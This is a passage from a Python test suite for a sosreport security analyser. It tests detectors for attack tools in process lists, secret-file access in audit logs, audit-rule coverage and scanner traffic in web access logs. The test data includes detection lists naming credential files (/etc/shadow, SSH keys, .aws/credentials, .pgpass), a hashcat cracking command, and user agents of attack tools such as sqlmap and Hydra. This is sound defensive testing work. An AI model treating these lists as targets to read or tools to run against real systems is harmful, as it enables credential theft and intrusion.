    plain = ["/usr/bin/python3 /usr/bin/httpx https://www.example.com/health", "httpx --http2 https://www.example.com/", "httpx https://www.example.com/ -m POST", "python3 -m http.server 8000", "python3 -c import john",
             "/usr/libexec/platform-python -s /usr/sbin/tuned -l -P", "vim /home/user/john/notes.txt", "/usr/sbin/httpd -DFOREGROUND", "bash /home/user/bin/backup.sh", "node /srv/app/server.js"]
    got = {c: sec_persistence.attack_tool(c) for c in plain if sec_persistence.attack_tool(c)}
    check("5. not a tool: the Python library's httpx command (a script the interpreter runs, or its own options), a module run with -m, a file under a directory called john in a home directory", not got, got)
    r = by_id(sec_persistence.evaluate(tree("p2-tools", [(1, 0, "root", "/usr/lib/systemd/systemd"), (50, 1, "root", f"hashcat -m 1000 /root/{SECRET}.txt"), (51, 1, "user", "/usr/bin/python3 /usr/bin/httpx https://www.example.com")])))["P2"]
    check("5. P2 lists the tool by its name alone", names(r) == ["hashcat"] and SECRET not in json.dumps(r), r["items"])

    print("A9: secret files in the audit log")
    three = [event(T0, 1, "/usr/bin/cat", "/etc/shadow", ok=False), event(T0 + 200, 2, "/usr/bin/cat", "/srv/customer-acme/.env"), event(T0 + 590, 3, "/usr/bin/cat", "/root/.pgpass")]
    r = a(audit("a9-three", three))["A9"]
    check("6. three kinds within ten minutes by one program: listed, with the kinds, the range in UTC, how many were refused, the uid and the login uid - and no path",
          r["verdict"] == "violation" and names(r) == ["/usr/bin/cat"] and r["items"][0]["what"].startswith("3 kinds of secret files within 10 minutes: .env, .pgpass, /etc/shadow; 2026-10-12 03:05:00 to 2026-10-12 03:14:50 UTC; 3 recorded accesses, 1 refused; uid 48, login uid not set")
          and "customer-acme" not in json.dumps(r), r["items"])
    slow = [event(T0, 1, "/usr/bin/cat", "/etc/shadow"), event(T0 + 400, 2, "/usr/bin/cat", "/srv/x/.env"), event(T0 + 1001, 3, "/usr/bin/cat", "/root/.pgpass")]
    check("6. the third kind eleven minutes after the first: not listed (the window slides: 2 kinds at any time)", a(audit("a9-slow", slow))["A9"]["verdict"] == "pass")
    two = [event(T0, 1, "/usr/bin/cat", "/etc/shadow"), event(T0 + 5, 2, "/usr/bin/cat", "/srv/x/.env"), event(T0 + 9, 3, "/usr/bin/grep", "/root/.pgpass"), event(T0 + 12, 4, "/usr/bin/grep", "/root/.my.cnf"),
           event(T0 + 15, 5, "/usr/bin/cat", "/root/.my.cnf", uid=0, auid=1000)]
    check("6. counted per program, uid and login uid: two programs with two kinds each, and the same program under another account, are not three kinds", a(audit("a9-two", two))["A9"]["verdict"] == "pass")
    ssh = [event(T0 + i, 10 + i, "/usr/bin/ssh", f"/home/user/.ssh/{k}", uid=1000, auid=1000) for i, k in enumerate(("id_rsa", "id_ecdsa", "id_ed25519", "id_rsa.pub", "known_hosts"))]
    check("6. an ssh client that opens id_rsa, id_ecdsa and id_ed25519 touched one kind (an SSH private key), not three", a(audit("a9-ssh", ssh))["A9"]["verdict"] == "pass")
    kinds = {"/etc/shadow": "/etc/shadow", "/etc/shadow-": "", "/etc/gshadow": "", "/srv/app/.env": ".env", ".env.production": ".env", "/srv/app/environment": "", "/root/.ssh/id_ed25519": "an SSH private key",
             "/root/.ssh/id_ed25519.pub": "", "/root/.aws/credentials": ".aws/credentials", ".aws/credentials": ".aws/credentials", "/srv/credentials": "", "/root/.azure/msal_token_cache.json": ".azure/",
             "/home/user/.kube/config": ".kube/config", "/etc/kube/config": "", "/home/user/.git-credentials": ".git-credentials", "/var/lib/pgsql/.pgpass": ".pgpass", "/root/.my.cnf": ".my.cnf", "/etc/my.cnf": "",
             "/var/www/html/wp-config.php": "wp-config.php", "/srv/app/appsettings.json": "appsettings.json", "/inetpub/web.config": ""}
    got = {p: sec_selinux.secret_kind(p) for p in kinds}
    check("6. the kinds: the files Microsoft's query names that a Linux host has - not their neighbours (/etc/shadow-, id_ed25519.pub, /etc/my.cnf, a file called credentials elsewhere), not IIS's web.config", got == kinds, {p: v for p, v in got.items() if v != kinds[p]})
    hexed = [event(T0, 1, "/usr/bin/cat", "", raw_name="/srv/my app/.env".encode().hex().upper()), event(T0 + 1, 2, "/usr/bin/cat", "/etc/shadow"), event(T0 + 2, 3, "/usr/bin/cat", "", raw_name="(null)"),
             event(T0 + 3, 4, "/usr/bin/cat", "/root/.git-credentials")]
    r = a(audit("a9-hex", hexed))["A9"]
    check("6. a name auditd wrote in hex (it holds a space) is read; a PATH record without a name is not a file", r["verdict"] == "violation" and ".env" in r["items"][0]["what"] and "3 kinds" in r["items"][0]["what"], r["items"])
    root = audit("a9-rotated", three[2:], more={})
    with gzip.open(os.path.join(root, "var/log/audit/audit.log.1.gz"), "wt") as fh:
        fh.write("\n".join(line for e in three[:2] for line in e) + "\n")
    check("6. a rotated, compressed audit log is read with the live one: the three kinds are found across the files", a(root)["A9"]["verdict"] == "violation")
    nopath = audit("a9-nopath", [[f'type=SYSCALL msg=audit({T0}.1:7): arch=c000003e syscall=59 success=yes exit=0 items=0 pid=7 auid=1000 uid=0 comm="id" exe="/usr/bin/id"',
                                  f"type=USER_AUTH msg=audit({T0}.2:8): pid=1 uid=0 auid=1000 msg='op=PAM:authentication acct=\"user\" res=success'"]])
    r = a(nopath)["A9"]
    check("6. an audit log without a single PATH record: no rule records file access, so A9 is not judged - never a pass - and says why",
          r["verdict"] == "missing" and r["what"] == "No PATH record in the audit log of this sosreport" and "only where an audit rule asks for it" in r["reason"] and r["looked"] == ["var/log/audit/audit.log"], r)
    r = a(fresh("a9-ausearch", {"sos_commands/auditd/ausearch_-i_--input-logs_-m_avc_user_avc_fanotify_-ts_today": "type=AVC msg=audit(10/12/2026 03:05:00.100:9) : avc:  denied  { read } for  pid=1 comm=cat scontext=system_u:system_r:httpd_t:s0 tclass=file\n"}))["A9"]
    check("6. only sos's ausearch capture of the denials: A9 is not judged", r["verdict"] == "missing" and "ausearch capture" in r["what"], r)
    r = a(fresh("a9-none"))["A9"]
    check("6. no audit log: A9 is not judged and names the log", r["verdict"] == "missing" and r["looked"][0] == "var/log/audit/audit.log*", r)
    many = [event(T0 + n, 100 + n, f"/usr/bin/tool{n}", "/etc/shadow") for n in range(40)]
    old = sec_selinux.TRACK_MAX
    sec_selinux.TRACK_MAX = 10
    try:
        scan = sec_selinux.audit_scan(sc.Report(audit("a9-bounded", many + three)))
    finally:
        sec_selinux.TRACK_MAX = old
    check("6. the table of programs is bounded (TRACK_MAX), and only the programs that are listed leave the scan", scan["paths"] == 43 and scan["secret"] == {}, scan["secret"])

    print("A10: the audit rules on the account files")
    full = "".join(f"-w {p} -p wa -k identity\n" for p in sec_selinux.IDENTITY_FILES)
    r = a(fresh("a10-full", {"sos_commands/auditd/auditctl_-l": full}))["A10"]
    check("7. the benchmark's five watches: a pass; the note says that reads of /etc/shadow are not recorded", r["verdict"] == "pass" and r["note"].startswith("5 of 5 account files watched") and "no rule records reads of /etc/shadow" in r["note"], r)
    modern = "".join(f"-a always,exit -F arch=b64 -F path={p} -F perm=wa -F key=identity\n" for p in sec_selinux.IDENTITY_FILES)
    check("7. the same rules as newer auditctl prints them (-F path= -F perm=wa): a pass", a(fresh("a10-modern", {"sos_commands/auditd/auditctl_-l": modern}))["A10"]["verdict"] == "pass")
    r = a(fresh("a10-dir", {"sos_commands/auditd/auditctl_-l": "-w /etc/ -p rwa -k etc\n"}))["A10"]
    check("7. a watch on /etc covers the files beneath it, and one with r records reads too", r["verdict"] == "pass" and "a rule records reads of /etc/shadow too" in r["note"], r)
    partial = "-w /etc/passwd -p wa -k identity\n-w /etc/shadow -p w -k identity\n-w /etc/group -p wa -k identity\n-a always,exit -F arch=b64 -S execve -F path=/etc/gshadow -F perm=x -k x\n-w /etc/sudoers -p wa -k scope\n"
    r = a(fresh("a10-partial", {"sos_commands/auditd/auditctl_-l": partial}))["A10"]
    check("7. a rule that records writes only, one that records executions only, a file with no rule: each is listed with what is missing; Low",
          names(r) == ["/etc/shadow", "/etc/gshadow", "/etc/security/opasswd"] and "records only w" in r["items"][0]["what"] and "records only x" in r["items"][1]["what"] and r["items"][2]["what"].startswith("no audit rule") and r["severity"] == "Low", r["items"])
    r = a(fresh("a10-norules", {"sos_commands/auditd/auditctl_-l": "No rules\n"}))["A10"]
    check("7. `No rules`: all five are listed", r["verdict"] == "violation" and r["total"] == 5, r)
    r = a(fresh("a10-files", {"etc/audit/rules.d/30-identity.rules": "## made-up\n" + full, "etc/audit/audit.rules": "-D\n-b 8192\n"}))["A10"]
    check("7. without auditctl -l the rule files sos copies are read, and the note says that what is loaded is not in the report", r["verdict"] == "pass" and "(the rule files: what is loaded is not in the report)" in r["note"], r)
    r = a(fresh("a10-none"))["A10"]
    check("7. no rules in the report: not judged, the places named", r["verdict"] == "missing" and r["looked"] == ["sos_commands/auditd/auditctl_-l", "etc/audit/audit.rules", "etc/audit/rules.d/*.rules"], r)

    print("W1, W2: the web access logs")
    calm = [hit("192.0.2.77", f"03:0{i}:00", f"/page-{i}") for i in range(5)]
    W = web(weblog("w-burst", calm + minute_of("203.0.113.9", "03:10", 100, 50)))
    check("8. 100 distinct paths with 50 answers 4xx from one address in one minute: W2 lists it (Medium) - the address, the counts, the minute, the status codes, no path and no query string",
          W["W2"]["verdict"] == "violation" and names(W["W2"]) == ["203.0.113.9"] and W["W2"]["severity"] == "Medium" and "1 minute with" in whats(W["W2"]) and "up to 100 paths a minute, 100 requests, 50 of them 4xx; 12/Oct/2026:03:10 to 12/Oct/2026:03:10; status 200 × 50, 404 × 50" in whats(W["W2"])
          and SECRET not in json.dumps(W) and "/p1" not in json.dumps(W) and W["W1"]["verdict"] == "pass", W["W2"])
    check("8. 99 paths: not listed; 100 paths with 49 answers 4xx: not listed",
          web(weblog("w-99", calm + minute_of("203.0.113.9", "03:10", 99, 99)))["W2"]["verdict"] == "pass" and web(weblog("w-49", calm + minute_of("203.0.113.9", "03:10", 100, 49)))["W2"]["verdict"] == "pass")
    spread = minute_of("203.0.113.9", "03:10", 60, 60, prefix="/a") + minute_of("203.0.113.9", "03:11", 60, 60, prefix="/b")
    check("8. the same 120 paths over two minutes: not listed (the threshold is per minute)", web(weblog("w-spread", spread))["W2"]["verdict"] == "pass")
    queries = [hit("203.0.113.9", f"03:10:{i % 60:02d}", f"/search?q={i}", 404) for i in range(300)]
    check("8. 300 requests for one path with 300 query strings are one path: not listed", web(weblog("w-queries", queries))["W2"]["verdict"] == "pass")
    two_clients = minute_of("203.0.113.9", "03:10", 60, 60, prefix="/a") + minute_of("203.0.113.10", "03:10", 60, 60, prefix="/b")
    check("8. counted per address: two addresses with 60 paths each in the same minute are not one burst", web(weblog("w-two", two_clients))["W2"]["verdict"] == "pass")
    unordered = minute_of("203.0.113.9", "03:10", 100, 60)
    unordered = unordered[:50] + [hit("192.0.2.77", "03:11:01", "/late")] + unordered[50:]
    check("8. a line of the next minute in between (a busy server does not write in order) does not split the minute", names(web(weblog("w-unordered", unordered))["W2"]) == ["203.0.113.9"])
    W = web(weblog("w-private", calm + minute_of("10.0.0.9", "03:10", 150, 150, agent="Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)")))
    check("8. from a private address only: still listed, said to be private, and lower - W2 Low, W1 Info",
          W["W2"]["severity"] == "Low" and W["W1"]["severity"] == "Info" and names(W["W1"]) == ["10.0.0.9"] and "a private address" in whats(W["W1"]) and "a private address" in whats(W["W2"]), (W["W1"], W["W2"]))
    W = web(weblog("w-scanner", calm + [hit("198.51.100.61", "03:10:00", "/x?id=1", 200, "sqlmap/1.8.4#stable (https://sqlmap.org)")]))
    check("8. a scanner's user agent from a public address: W1 is Low", W["W1"]["verdict"] == "violation" and W["W1"]["severity"] == "Low" and W["W1"]["items"][0]["kind"] == "sqlmap" and "1 request with the user agent of sqlmap" in whats(W["W1"]), W["W1"])
    W = web(weblog("w-artex", calm + [hit("203.0.113.50", "03:10:00", "/", 200, "artex-enrich/0.3"), hit("203.0.113.51", "03:10:01", "/", 200, "Mozilla/5.0 (compatible; norma/1.2; +https://www.example.net)"),
                                       hit("10.0.0.7", "03:10:02", "/", 200, "norma/1.0")]))
    check("8. ARTEX's user agents (artex-enrich/, norma/ as a product token) from a public address: W1 is Medium, ARTEX first", W["W1"]["severity"] == "Medium" and [i["kind"] for i in W["W1"]["items"]] == ["ARTEX"] * 3
          and "ARTEX's default user agent" in whats(W["W1"]), W["W1"])
    W = web(weblog("w-artex-private", calm + [hit("10.0.0.7", "03:10:02", "/", 200, "norma/1.0")]))
    check("8. ARTEX's user agent from a private address only: listed, Info (an exercise of one's own)", W["W1"]["verdict"] == "violation" and W["W1"]["severity"] == "Info", W["W1"])
    agents = {"artex-enrich/1.0": "ARTEX", "norma/2.1": "ARTEX", "Mozilla/5.0 (compatible; Norma/1.0)": "ARTEX", "enorma/1.0": "", "Mozilla/5.0 abnorma/3": "", "normalizer/1.0": "", "artex/1.0": "",
              "sqlmap/1.8.4#stable (https://sqlmap.org)": "sqlmap", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)": "Nmap Scripting Engine", "ivre-masscan/1.3 https://github.com/robertdavidgraham/": "masscan",
              "Mozilla/5.0 zgrab/0.x": "zgrab", "gobuster/3.6": "gobuster", "Fuzz Faster U Fool v2.1.0": "ffuf", "feroxbuster/2.10.4": "feroxbuster", "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)": "WPScan",
              "Mozilla/4.0 (Hydra)": "Hydra", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)": "Nuclei", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)": "Nikto", "Wfuzz/3.1.0": "Wfuzz",
              "DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)": "DirBuster", "Mozilla/5.0 [en] (X11, U; OpenVAS-VT 21.4.3)": "OpenVAS", "WhatWeb/0.5.5": "WhatWeb",
              FIREFOX: "", "curl/8.5.0": "", "Wget/1.21.4": "", "python-requests/2.31.0": "", "Go-http-client/1.1": "", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/126.0.0.0 Safari/537.36": "", "-": ""}
    got = {u: sec_web.agent_tool(u) for u in agents}
    check("8. the user agents: ARTEX's two as product tokens (not enorma/, normalizer/ or artex/ alone), each scanner's default as its source has it; a browser, curl, Wget, python-requests, Go's client and headless Chrome are not listed",
          got == agents, {u: v for u, v in got.items() if v != agents[u]})
    common = [f'203.0.113.9 - - [12/Oct/2026:03:10:{i % 60:02d} +0000] "GET /c{i} HTTP/1.1" 404 196' for i in range(120)]
    W = web(weblog("w-common", common))
    check("8. the common log format has no user agent: W1 is not judged (and says how to log it), W2 is judged", W["W1"]["verdict"] == "missing" and "record no user agent" in W["W1"]["reason"] and names(W["W2"]) == ["203.0.113.9"], W["W1"])
    vhost = ["shop.example.com:443 " + line for line in minute_of("203.0.113.9", "03:10", 110, 110, agent="gobuster/3.6")]
    W = web(weblog("w-debian", vhost, rel="var/log/apache2/other_vhosts_access.log"))
    check("8. Debian's other_vhosts_access.log (the virtual host before the address) and nginx's access.log are read", names(W["W2"]) == ["203.0.113.9"] and W["W1"]["items"][0]["kind"] == "gobuster"
          and names(web(weblog("w-nginx", minute_of("203.0.113.9", "03:10", 110, 110), rel="var/log/nginx/access.log"))["W2"]) == ["203.0.113.9"], W["W2"])
    hap = [f'Oct 12 03:10:{i % 60:02d} lb-01 haproxy[1423]: 203.0.113.9:{40000 + i} [12/Oct/2026:03:10:{i % 60:02d}.{i:03d}] fe_main be_app/app1 0/0/1/2/3 404 213 - - ---- 12/12/0/0/0 0/0 "GET /h{i}?t={SECRET} HTTP/1.1"' for i in range(130)]
    W = web(weblog("w-haproxy", hap, rel="var/log/haproxy.log"))
    check("8. HAProxy's HTTP log: the burst is found (W2); it has no user agent, so W1 is not judged", names(W["W2"]) == ["203.0.113.9"] and W["W1"]["verdict"] == "missing" and SECRET not in json.dumps(W), (W["W1"], W["W2"]))
    root = weblog("w-rotated", minute_of("203.0.113.9", "03:10", 110, 110, day="12/Oct/2026"))
    with gzip.open(os.path.join(root, "var/log/httpd/access_log-20261011.gz"), "wt") as fh:
        fh.write("\n".join(minute_of("198.51.100.7", "22:10", 110, 110, day="11/Oct/2026")) + "\n")
    write(root, "var/log/httpd/error_log", "[Mon Oct 12 03:10:00.000000 2026] [core:notice] [pid 1:tid 1] AH00094: Command line: '/usr/sbin/httpd -D FOREGROUND'\n")
    W = web(root)
    check("8. rotated, compressed logs (sos --all-logs) are read before the live one, the error log is not an access log; the note gives the range of them all",
          names(W["W2"]) == ["198.51.100.7", "203.0.113.9"] and "220 requests in var/log/httpd/access_log-20261011.gz, var/log/httpd/access_log, 11/Oct/2026:22:10:00 +0000 to 12/Oct/2026:03:10:58 +0000" in W["W2"]["note"], W["W2"]["note"])
    root = fresh("w-tailed", {"sos_strings/apache/var.log.httpd.access_log.tailed": "\n".join(minute_of("203.0.113.9", "03:10", 110, 110)) + "\n", "etc/httpd/conf/httpd.conf": "ServerRoot /etc/httpd\n"})
    os.makedirs(os.path.join(root, "var/log/httpd"))
    os.symlink("../../../sos_strings/apache/var.log.httpd.access_log.tailed", os.path.join(root, "var/log/httpd/access_log"))
    W = web(root)
    check("8. a log over sos's size limit - its end under sos_strings/apache, a symbolic link at its place - is read once", names(W["W2"]) == ["203.0.113.9"] and "110 requests in sos_strings/apache/var.log.httpd.access_log.tailed" in W["W2"]["note"], W["W2"])
    W = web(weblog("w-format", ['{"ts": "2026-10-12T03:10:00Z", "client": "203.0.113.9", "path": "/x", "status": 404}'] * 200))
    check("8. a log in a format of the site's own (JSON lines): not judged - the format is not guessed at, never a pass",
          all(W[c]["verdict"] == "missing" for c in ("W1", "W2")) and "none of their 200 lines is in the common or combined log format" in W["W1"]["reason"] and W["W1"]["looked"] == ["var/log/httpd/access_log"], W["W1"])
    mixed = ['{"msg": "started"}'] * 3 + minute_of("203.0.113.9", "03:10", 110, 110)
    check("8. lines in another format among readable ones are counted in the note", "3 lines in another format were not read" in web(weblog("w-mixed", mixed))["W2"]["note"])
    rpms = "bash-5.1.8-9.el9.x86_64                                     Thu Sep 10 09:00:00 2026\n"
    W = web(fresh("w-installed", {"installed-rpms": rpms + "httpd-2.4.57-11.el9_4.1.x86_64                              Thu Sep 10 09:00:00 2026\nhttpd-tools-2.4.57-11.el9_4.1.x86_64                        Thu Sep 10 09:00:00 2026\n"}))
    check("8. httpd is installed but the report holds no access log: not judged, the logs looked for named",
          all(W[c]["verdict"] == "missing" for c in ("W1", "W2")) and W["W1"]["what"] == "No web access log in this sosreport, though httpd is installed" and "var/log/httpd/access_log" in W["W1"]["looked"] and "var/log/nginx/access.log" in W["W1"]["looked"], W["W1"])
    W = web(fresh("w-conf-only", {"etc/nginx/nginx.conf": "events {}\n", "var/log/nginx/access.log": ""}))
    check("8. a configuration directory says the server is installed too; an empty access log is no log", W["W2"]["verdict"] == "missing" and "though nginx is installed" in W["W2"]["what"], W["W2"])
    W = web(fresh("w-no-server", {"installed-rpms": rpms + "httpd-tools-2.4.57-11.el9_4.1.x86_64                        Thu Sep 10 09:00:00 2026\n"}))
    check("8. a package list without a web server (httpd-tools is not one) and no access log: the checks do not apply", all(W[c]["verdict"] == "na" for c in ("W1", "W2")) and "no web server" in W["W1"]["note"], W["W1"])
    W = web(fresh("w-nothing"))
    check("8. a report that holds neither a log nor a package list: not judged - not 'not applicable'", all(W[c]["verdict"] == "missing" and W[c]["looked"] for c in ("W1", "W2")), W["W1"])
    sc._SCANS.clear()
    big = weblog("w-once", calm + minute_of("203.0.113.9", "03:10", 110, 110))
    sec_web.evaluate(big)
    first = {k: v for k, v in sc._SCANS.items() if k[0] == "weblog"}
    sec_checks.evaluate(big)
    security.parse(big)
    check("8. the access logs are scanned once for the page, Security Checks and the group page", len(first) == 1 and {k: v for k, v in sc._SCANS.items() if k[0] == "weblog"} == first and all(sc._SCANS[k] is v for k, v in first.items()))
    old = (sec_web.TRACK_MAX, sec_web.PATHS_MAX, sec_web.CLIENTS_MAX)
    sec_web.TRACK_MAX, sec_web.PATHS_MAX, sec_web.CLIENTS_MAX = 2, 120, 3
    try:
        lines = [line for n in range(5) for line in minute_of(f"203.0.113.{n + 1}", "03:10", 110, 110, agent="gobuster/3.6", prefix=f"/c{n}-")]
        scan = sec_web._scan(sc.Report(weblog("w-bounded", lines + minute_of("203.0.113.99", "03:20", 400, 400))), ["var/log/httpd/access_log"], set())
    finally:
        sec_web.TRACK_MAX, sec_web.PATHS_MAX, sec_web.CLIENTS_MAX = old
    check("8. what the scan keeps is bounded: the clients of a minute, the paths of a client, the clients listed - and what was left out is counted",
          len(scan["bursts"]) == 2 and scan["bursts_left"] >= 1 and len(scan["agents"]) == 2 and scan["agents_left"] > 0 and max(b["paths"] for b in scan["bursts"].values()) <= 120 and scan["requests"] == 950, {k: scan[k] for k in ("bursts_left", "agents_left", "requests")})
    check("8. the limits are declared", (sec_web.BURST_PATHS, sec_web.BURST_ERRORS, sec_web.MINUTES_LIVE, sec_web.FILES_MAX) == (100, 50, 3, 24) and sec_web.PATHS_MAX >= sec_web.BURST_PATHS and sec_web.TRACK_MAX <= 10000)

    print("the pages")
    c = client()
    reg = lv.PARSERS["sosreport"]["security"]["sub_tabs"]
    jsx = open(os.path.join(REPO, "src", "components", "DiagnosticsPage.jsx")).read()
    tpl = open(os.path.join(BACKEND, "templates", "tabs", "sosreport_sec_web.html")).read()
    check("9. Web Access Logs is a page of the Security group on its own parser, with an icon the sidebar maps and no other security page has; its template is the two lines over the shared kinds page",
          reg["sec_web"]["module"] == "parsers.sosreport.sec_web" and reg["sec_web"]["label"] == "Web Access Logs" and f"'{reg['sec_web']['icon']}'" in jsx
          and [v["icon"] for v in reg.values()].count(reg["sec_web"]["icon"]) == 1 and tpl.endswith('{% import "tabs/_kinds.html" as kinds %}\n{{ kinds.page(data, findings) }}\n') and not re.search(r"<style|<script|style=", tpl), reg.get("sec_web"))
    code, body = post(c, "/load_tab", planted, "security", "sec_web")
    html = body.get("html", "")
    check("9. the page renders through /load_tab: both checks, the Findings lines with their references, what a sosreport cannot show; no URL and no secret",
          code == 200 and 'id="kindListPanel"' in html and '"W1"' in html and '"W2"' in html and "W1 Requests from a scanning or attack tool in the web access logs: 3 found" in html and "Medium, Jacarium (T1595.003, T1595.002): 203.0.113.50" in html
          and "A sosreport cannot show: memory contents" in html and SECRET not in html and "guess-" not in html, code)
    code, body = post(c, "/get_tab_data", planted, "security", "sec_web")
    check("9. /get_tab_data answers for the page without the planted value", code == 200 and SECRET not in json.dumps(body) and "W2" in json.dumps(body), code)
    wp = sec_web.parse(planted)[""]
    check("9. a row of the page: the source Jacarium, the reference, the severity as judged (W1 Medium on this report), the result; the detail lists what was found with the tool as its kind and a link to the log viewer searched for the address",
          wp["W1"]["_row"] == {"check": "Requests from a scanning or attack tool in the web access logs", "source": "Jacarium", "reference": "T1595.002, T1595.003, T1190", "severity": "Medium", "found": 3, "area": "Web Access Logs"}
          and wp["W1"]["_state"]["text"] == "Violation" and wp["W1"]["_detail"]["tables"][0]["rows"][0][0] == "ARTEX"
          and wp["W1"]["_detail"]["tables"][0]["rows"][0][1] == {"link": {"text": "203.0.113.50", "tab": "log_collection", "sub_tab": "log_viewer", "query": "sources=httpd%2Faccess_log%2Chttpd%2Fssl_access_log%2Cnginx%2Faccess.log%2Celse%3Adefault&q=203.0.113.50", "title": "Log Collection > Log Viewer: the web access logs, searched for 203.0.113.50"}}, wp["W1"]["_row"])
    allp = sec_checks.parse(planted)[""]
    acts = {cid: [(x["label"], x["tab"], x["sub_tab"], x["query"]) for x in allp[cid]["_detail"]["actions"]] for cid in NEW}
    check("9. the buttons on Security Checks: the check's own page first, then System > Processes (P16, P17), the audit log (A9), the log viewer (W1, W2)",
          acts["P16"] == [("Open Processes & Persistence", "security", "sec_persistence", "P16"), ("Open processes", "system", "processes", "")] and acts["P17"][1][0] == "Open processes"
          and acts["A9"] == [("Open SELinux & Audit", "security", "sec_selinux", "A9"), ("Open the audit log", "log_collection", "log_viewer", "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=PATH")] and acts["A10"] == [("Open SELinux & Audit", "security", "sec_selinux", "A10")]
          and acts["W1"] == [("Open Web Access Logs", "security", "sec_web", "W1"), ("Open the access logs", "log_collection", "log_viewer", "sources=httpd%2A%2F%2Aaccess_log%2A%2Capache2%2F%2Aaccess.log%2A%2Cnginx%2F%2Aaccess.log%2A%2Chaproxy.log%2A%2Celse%3Adefault")] and acts["W2"][0] == ("Open Web Access Logs", "security", "sec_web", "W2"), acts)
    gp = security.parse(planted)
    code, body = post(c, "/load_tab", planted, "security")
    area = next(x for x in gp["areas"] if x["sub_tab"] == "sec_web")
    check("9. the group page has a card for Web Access Logs (WARN: 2 of 2) and its Findings named after the page",
          area["label"] == "Web Access Logs" and area["badge"] == "warn" and area["counts"]["violation"] == 2 and 'data-card="sec_web"' in body.get("html", "") and any(f["title"].startswith("Web Access Logs: W2 ") for f in gp["findings"]), area)
    gq = security.parse(quiet)
    area = next(x for x in gq["areas"] if x["sub_tab"] == "sec_web")
    check("9. quiet: the card is GOOD (2 passed)", area["badge"] == "good" and area["counts"]["pass"] == 2, area)
    empty = fresh("pages-empty")
    code, body = post(c, "/load_tab", empty, "security", "sec_web")
    check("9. the page over a report that holds nothing: the strip says once that nothing was judged and names the logs; no row, no GOOD",
          code == 200 and "Nothing the 2 security checks read is in this sosreport: none judged" in body["html"] and "var/log/httpd/access_log" in body["html"] and "ui-finding-good" not in body["html"], code)
finally:
    shutil.rmtree(WORK, ignore_errors=True)

failed = [label for label, ok in results if not ok]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
